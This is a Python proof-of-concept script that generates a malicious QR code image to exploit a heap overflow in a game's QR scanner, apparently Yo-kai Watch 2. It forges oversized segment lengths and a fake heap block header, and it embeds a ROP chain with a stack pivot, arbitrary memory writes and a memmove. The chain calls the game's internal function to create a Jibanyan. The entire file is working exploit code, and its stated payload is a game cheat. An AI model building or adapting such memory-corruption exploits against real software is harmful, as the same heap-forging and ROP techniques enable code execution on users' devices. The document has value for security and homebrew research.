#!/usr/bin/env python3
import os
import struct

import qrcode
import qrcode.base
import qrcode.util
from PIL import Image
from qrcode.constants import ERROR_CORRECT_L
from qrcode.util import BitBuffer, create_bytes

# QR result buffer and adjacent heap blocks.
B = 0x1657AFF4
P = B + 0x40
N = B + 0x997B4
H0 = B - 0x1C0628
N_SIZE = 0x28
NEXT_BLOCK_ADDR = N + 0x28 + N_SIZE
N_OWNER_ADDR = 0x08C53AB8

# Game objects referenced by the fake screen object.
DEV = 0x00857CC8
FIELD = 0x08A0B310
BK = 0x08D87360
RPG_T = 0x08D87380
FIELD_REF_SLOT_ADDR = 0x008594AC

# Functions and ROP gadgets for this game version.
PIVOT = 0x0011E678  # Context load and stack pivot
POP_R0_TO_R3_R10_PC = 0x0019A7C0  # POP {R0-R3,R10,PC}
STR_R1_R2 = 0x00361290  # STR R1,[R2]; BX LR
MEMMOVE_FUNC = 0x0018A2E0  # PUSH {R0,LR}; BL memmove; POP {R0,PC}
STORE_RESULT_RET = 0x00135608  # STR R0,[R4]; MOV R0,R5; POP {R4-R6,PC}
RET_TRUE = 0x00151E54  # MOV R0,#1; BX LR
POP_R4_TO_R8_PC = 0x001145A0  # POP {R4-R8,PC}
CREATE_YOKAI_FUNC = 0x003AC730  # Create a yokai; incoming R0 is unused.
YOKAI_PARAM_ID = 0xA3A68AA8  # Jibanyan parameter ID

# Call stack and return record.
CALLER_SP = 0x0FFFFEE8
SCRATCH_ADDR = 0x00906868
RECORD_LEN = 0x10

# Payload object layout.
GEN_CTX_OFF = 0x058
INITIAL_STACK_OFF = 0x0A0
EXIT_CTX_OFF = 0x100
OBJ_LEN = 0x140
PREFIX_LEN = 27
FIRST_SEGMENT_LEN = PREFIX_LEN + OBJ_LEN
TARGET_HEADER_DATA_OFF = N - (B + 37)

# QR image configuration.
QR_ECC = ERROR_CORRECT_L
QR_MASK = 1


def p32(buf, off, val):
    struct.pack_into("<I", buf, off, val)


def build_fake_object():
    b = bytearray(OBJ_LEN)

    # Initial fake screen object / PIVOT context.  R1/R2 are already FIELD
    # and RPG_T, so the first STR_R1_R2 writes [RPG_T] = FIELD.
    p32(b, 0x00, P + 0x40)
    p32(b, 0x04, FIELD)
    p32(b, 0x08, RPG_T)
    p32(b, 0x0C, 0)
    p32(b, 0x14, 1)
    p32(b, 0x34, P + INITIAL_STACK_OFF)
    p32(b, 0x38, POP_R0_TO_R3_R10_PC)
    p32(b, 0x3C, STR_R1_R2)
    for off in range(0x40, 0x58, 4):
        p32(b, off, PIVOT)

    # Creation context.  R4 is the result slot; R5 is the context PIVOT
    # loads after STORE_RESULT_RET, which is the exit context.
    g = GEN_CTX_OFF
    p32(b, g + 0x00, 0)
    p32(b, g + 0x04, 0)
    p32(b, g + 0x08, YOKAI_PARAM_ID)
    p32(b, g + 0x0C, 0)
    p32(b, g + 0x10, SCRATCH_ADDR + RECORD_LEN)
    p32(b, g + 0x14, P + EXIT_CTX_OFF)
    for off in range(0x18, 0x34, 4):
        p32(b, g + off, 0)
    p32(b, g + 0x2C, RET_TRUE)  # Also fills fake-vtable slot P+0x84.
    p32(b, g + 0x34, SCRATCH_ADDR)
    p32(b, g + 0x38, STORE_RESULT_RET)
    p32(b, g + 0x3C, CREATE_YOKAI_FUNC)

    # Exit context.  The first 16 bytes are the record copied to the call
    # stack for the POP {R4-R6,PC} in STORE_RESULT_RET.
    e = EXIT_CTX_OFF
    p32(b, e + 0x00, 0)
    p32(b, e + 0x04, 0)
    p32(b, e + 0x08, 0)
    p32(b, e + 0x0C, PIVOT)
    for off in range(0x10, 0x24, 4):
        p32(b, e + off, 0)
    p32(b, e + 0x24, P)  # R9
    for off in range(0x28, 0x34, 4):
        p32(b, e + off, 0)
    p32(b, e + 0x34, CALLER_SP)
    p32(b, e + 0x38, 0)
    p32(b, e + 0x3C, POP_R4_TO_R8_PC)

    # Stage frames, executed by POP_R0_TO_R3_R10_PC.
    s = INITIAL_STACK_OFF

    def frame(off, r0, r1, r2, r3, pc):
        p32(b, off + 0x00, r0)
        p32(b, off + 0x04, r1)
        p32(b, off + 0x08, r2)
        p32(b, off + 0x0C, r3)
        p32(b, off + 0x10, 0)
        p32(b, off + 0x14, pc)

    frame(s + 0x00, 0, FIELD, RPG_T, 0, STR_R1_R2)
    frame(s + 0x18, 0, FIELD, FIELD_REF_SLOT_ADDR, 0, STR_R1_R2)
    frame(s + 0x30, SCRATCH_ADDR, P + EXIT_CTX_OFF, RECORD_LEN, 0, MEMMOVE_FUNC)
    frame(s + 0x48, P + GEN_CTX_OFF, 0, 0, 0, PIVOT)
    return b


def build_fake_heap_header():
    b = bytearray(40)
    p32(b, 0x00, DEV)
    p32(b, 0x04, H0)
    p32(b, 0x08, NEXT_BLOCK_ADDR)
    p32(b, 0x0C, 0)
    p32(b, 0x10, N_OWNER_ADDR)
    p32(b, 0x14, N_SIZE)
    p32(b, 0x18, N_SIZE)
    p32(b, 0x1C, 0x00020000)
    p32(b, 0x20, P)
    p32(b, 0x24, BK)
    return b


def build_first_segment():
    b = bytearray(FIRST_SEGMENT_LEN)
    b[PREFIX_LEN:] = build_fake_object()
    return b


def build_declared_lengths():
    remaining = TARGET_HEADER_DATA_OFF - FIRST_SEGMENT_LEN
    out = []
    while remaining > 65535:
        out.append(65535)
        remaining -= 65535
    out.append(remaining)
    return out


DECLARED_LENGTHS = build_declared_lengths()


def build_bitstream():
    bits = []

    def put(val, n):
        for i in range(n - 1, -1, -1):
            bits.append((val >> i) & 1)

    put(0b0100, 4)
    put(FIRST_SEGMENT_LEN, 16)
    for by in build_first_segment():
        put(by, 8)
    for count in DECLARED_LENGTHS:
        put(0b0011, 4)
        put(0, 4)
        put(0, 4)
        put(0, 8)
        put(0b0100, 4)
        put(count, 16)
    put(0b0100, 4)
    put(40, 16)
    for by in build_fake_heap_header():
        put(by, 8)
    put(0b0000, 4)
    while len(bits) % 8:
        bits.append(0)
    out = bytearray()
    for i in range(0, len(bits), 8):
        v = 0
        for j in range(8):
            v = (v << 1) | bits[i + j]
        out.append(v)
    return out


def choose_qr_version():
    need = len(build_bitstream())
    for version in range(1, 41):
        cap = sum(block.data_count for block in qrcode.base.rs_blocks(version, QR_ECC))
        if cap >= need:
            return version
    raise RuntimeError("payload does not fit a QR code")


QR_VERSION = choose_qr_version()


def build_image():
    scale = 8
    border = 4
    rs = qrcode.base.rs_blocks(QR_VERSION, QR_ECC)
    cap = sum(block.data_count for block in rs)
    data = build_bitstream()
    i = 0
    while len(data) < cap:
        data.append(0xEC if i % 2 == 0 else 0x11)
        i += 1

    def custom_create_data(version, error_correction, data_list):
        # Keep the callback signature; encode the prepared data instead of data_list.
        buf = BitBuffer()
        for by in data:
            buf.put(by, 8)
        return create_bytes(buf, qrcode.base.rs_blocks(version, error_correction))

    qrcode.util.create_data = custom_create_data
    qr = qrcode.QRCode(version=QR_VERSION, error_correction=QR_ECC, box_size=1,
                       border=0, mask_pattern=QR_MASK)
    qr.make(fit=False)
    modules = qr.modules

    dim = (len(modules) + 2 * border) * scale
    W, H = 1280, 1280
    img = Image.new("L", (W, H), 255)
    ox = (W - dim) // 2
    oy = (H - dim) // 2
    for y, row in enumerate(modules):
        for x, dark in enumerate(row):
            if dark:
                x0 = ox + (x + border) * scale
                y0 = oy + (y + border) * scale
                for dy in range(scale):
                    for dx in range(scale):
                        img.putpixel((x0 + dx, y0 + dy), 0)
    here = os.path.dirname(os.path.abspath(__file__))
    img.save(os.path.join(here, "yw2_qr_poc_norecovery.png"))


if __name__ == "__main__":
    build_image()
